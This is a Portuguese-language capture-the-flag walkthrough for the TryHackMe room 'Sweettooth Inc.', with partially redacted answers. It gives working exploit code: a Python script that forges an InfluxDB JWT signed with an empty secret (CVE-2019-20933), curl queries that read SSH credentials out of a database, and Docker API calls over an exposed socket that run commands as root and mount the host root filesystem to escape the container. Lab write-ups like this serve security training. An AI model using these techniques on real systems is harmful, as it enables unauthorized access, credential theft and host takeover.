# Sweettooth Inc.

Sala: [Sweettooth Inc.](https://tryhackme.com/room/sweettoothinc) · Categoria: Challenge

## Da telemetria ao acesso SSH

1. Inicie somente a Lab Machine e conecte a Kali local à VPN. Enumere todos os serviços com `nmap -sC -sV -p- IP`. A base InfluxDB aparece na porta 8086; o SSH do alvo usa 2222.
2. Consulte `http://IP:8086/debug/requests` para descobrir um usuário da base; esse endpoint pode demorar alguns segundos para responder. Examine também `/debug/vars` para outro nome de usuário presente na aplicação.
3. A versão vulnerável do InfluxDB aceita um JWT `HS256` assinado com segredo vazio (CVE-2019-20933). Gere um token com o usuário encontrado e uma expiração futura. Este trecho usa somente a biblioteca padrão do Python:

```bash
export DB_USER='<USUARIO_ENCONTRADO>'
TOKEN=$(python3 - <<'PY'
import base64, hashlib, hmac, json, os, time

def b64(value):
    raw = json.dumps(value, separators=(',', ':')).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b'=')

header = b64({'alg': 'HS256', 'typ': 'JWT'})
payload = b64({'username': os.environ['DB_USER'], 'exp': int(time.time()) + 3600})
message = header + b'.' + payload
signature = base64.urlsafe_b64encode(hmac.new(b'', message, hashlib.sha256).digest()).rstrip(b'=')
print((message + b'.' + signature).decode())
PY
)
```

Envie `Authorization: Bearer` ao endpoint `/query`. Para `SHOW DATABASES`, não é preciso escolher uma base; nas consultas seguintes, passe também `db`:

```bash
IP='<IP_DA_LAB_MACHINE>'
curl -sG "http://$IP:8086/query" -H "Authorization: Bearer $TOKEN" \
  --data-urlencode 'q=SHOW DATABASES'
curl -sG "http://$IP:8086/query" -H "Authorization: Bearer $TOKEN" \
  --data-urlencode 'db=tanks' --data-urlencode 'q=SELECT * FROM water_tank'
curl -sG "http://$IP:8086/query" -H "Authorization: Bearer $TOKEN" \
  --data-urlencode 'db=mixer' --data-urlencode 'q=SELECT MAX(motor_rpm) FROM mixer_stats'
curl -sG "http://$IP:8086/query" -H "Authorization: Bearer $TOKEN" \
  --data-urlencode 'db=creds' --data-urlencode 'q=SELECT * FROM ssh'
```

4. Na base `tanks`, localize o registro cujo campo `time` corresponde a `1621346400` segundos (ou `1621346400000000000` nanossegundos) e leia a coluna de temperatura, não a altura do tanque. A consulta de `MAX(motor_rpm)` fornece o maior giro. A base `creds` revela o usuário e a senha de SSH.
5. Entre com `ssh -p 2222 USUARIO@IP` e leia `~/user.txt`. Não coloque a senha em histórico persistente.

## Docker e o host

6. No contêiner, confira `id`, `ps aux` e as permissões de `/var/run/docker.sock`. O socket está acessível ao usuário, e um processo `socat` o expõe localmente na porta 8080. Abra um túnel SSH: `ssh -p 2222 -L 127.0.0.1:18080:127.0.0.1:8080 USUARIO@IP`. Mantenha essa sessão aberta enquanto consulta a API em outro terminal.
7. Da Kali, faça `curl -s http://127.0.0.1:18080/containers/json` para obter o nome do contêiner. Se não tiver o cliente Docker na Kali, use diretamente a API HTTP para executar um comando nele como root:

```bash
CONTAINER='<NOME_DO_CONTAINER_SEM_BARRA_INICIAL>'
EXEC_ID=$(curl -fsS -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"User":"root","Cmd":["/bin/sh","-c","cat /root/root.txt"]}' \
  "http://127.0.0.1:18080/containers/$CONTAINER/exec" \
  | python3 -c 'import json,sys; print(json.load(sys.stdin)["Id"])')
curl -fsS -X POST -H 'Content-Type: application/json' \
  -d '{"Detach":false,"Tty":true}' "http://127.0.0.1:18080/exec/$EXEC_ID/start"
```

8. Para ler a segunda flag, use a mesma Docker API para criar **um contêiner temporário** da imagem `influxdb:1.3.0` já presente no host. Monte a raiz do host em `/mnt` **somente para leitura** e execute `cat /mnt/root/root.txt`. O caminho `/root/root.txt` lido na etapa anterior pertence ao contêiner original; este pertence ao host:

```bash
HOST_ID=$(curl -fsS -H 'Content-Type: application/json' \
  -d '{"Image":"influxdb:1.3.0","Tty":true,"Cmd":["/bin/sh","-c","cat /mnt/root/root.txt"],"HostConfig":{"Binds":["/:/mnt:ro"]}}' \
  http://127.0.0.1:18080/containers/create \
  | python3 -c 'import json,sys; print(json.load(sys.stdin)["Id"])')
curl -fsS -X POST "http://127.0.0.1:18080/containers/$HOST_ID/start"
curl -fsS -X POST "http://127.0.0.1:18080/containers/$HOST_ID/wait"
curl -fsS "http://127.0.0.1:18080/containers/$HOST_ID/logs?stdout=1&stderr=1"
curl -fsS -X DELETE "http://127.0.0.1:18080/containers/$HOST_ID?force=1"
```

Confirme a saída dos logs antes de remover o contêiner. Feche o túnel SSH e encerre a Lab Machine após conferir as respostas.

## Tarefa 1, pergunta 1 - Start the machine and wait 5 minutes for it to startup.

Inicie a Lab Machine e espere os serviços subirem antes da varredura. Confirme que o alvo responde pela VPN da Kali local.

Resposta: sem entrada; clique em **Check**.

## Tarefa 2, pergunta 1 - Do a TCP portscan. What is the name of the database software running on one of these ports?

Execute `nmap -sC -sV -p- IP` e leia o banner do serviço na porta 8086. A identificação do produto do banco está no resultado da detecção de versão; confira também `/debug/requests` para distinguir o banco da aplicação web.

Resposta: `inf...`

## Tarefa 3, pergunta 1 - What is the database user you find?

Consulte `http://IP:8086/debug/requests` e examine o nome de usuário registrado nas requisições ao banco. Compare com `/debug/vars`; esses endpoints podem apresentar usuários de contextos diferentes. Use o usuário das requisições para montar o JWT mostrado acima.

Resposta: `o5y...`

## Tarefa 3, pergunta 2 - What was the temperature of the water tank at 1621346400 (UTC Unix Timestamp)?

Com o JWT, consulte `SELECT * FROM water_tank` na base `tanks`. Localize o registro cujo `time` é `1621346400000000000` em nanossegundos, equivalente ao segundo indicado na pergunta. Leia a coluna de temperatura desse registro, sem confundi-la com a altura do tanque.

Resposta: `2...`

## Tarefa 3, pergunta 3 - What is the highest rpm the motor of the mixer reached?

Envie `SELECT MAX(motor_rpm) FROM mixer_stats` à base `mixer` pelo endpoint `/query`, com o mesmo bearer token. Use o valor numérico devolvido pelo agregador, não o último giro cronológico.

Resposta: `4...`

## Tarefa 3, pergunta 4 - What username do you find in one of the databases?

Consulte `SELECT * FROM ssh` na base `creds`. Identifique a coluna de usuário usada para o SSH; mantenha a senha fora do histórico e do guia.

Resposta: `uzJ...`

## Tarefa 3, pergunta 5 - user.txt

Autentique-se com o usuário e a senha encontrados na base `creds`: `ssh -p 2222 <USUARIO>@IP`. No diretório pessoal, leia `cat ~/user.txt` e envie o valor do arquivo.

Resposta: `THM{V4w...}`

## Tarefa 4, pergunta 1 - /root/root.txt

No contêiner, confirme a exposição da API do Docker e crie o túnel SSH descrito acima. Use `/containers/<CONTAINER>/exec` com `User: root` para executar `cat /root/root.txt` dentro do contêiner. O retorno desse primeiro arquivo responde à tarefa 4.

Resposta: `THM{5qs...}`

## Tarefa 5, pergunta 1 - The second /root/root.txt

Pela mesma API, crie e execute o contêiner temporário com `/:/mnt:ro` mostrado na etapa 8. Consulte seus logs para ler `/mnt/root/root.txt` e remova o contêiner temporário. Esse é o segundo arquivo, no host, e seu conteúdo difere da flag do contêiner.

Resposta: `THM{nY2...}`

## Tarefa 6, pergunta 1 - This is a room by ripcurlz and ms.geeky. We hope you enjoyed it :)

Depois de conferir as duas flags de root e encerrar a Lab Machine, marque a etapa final na sala.

Resposta: sem entrada; clique em **Check**.

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
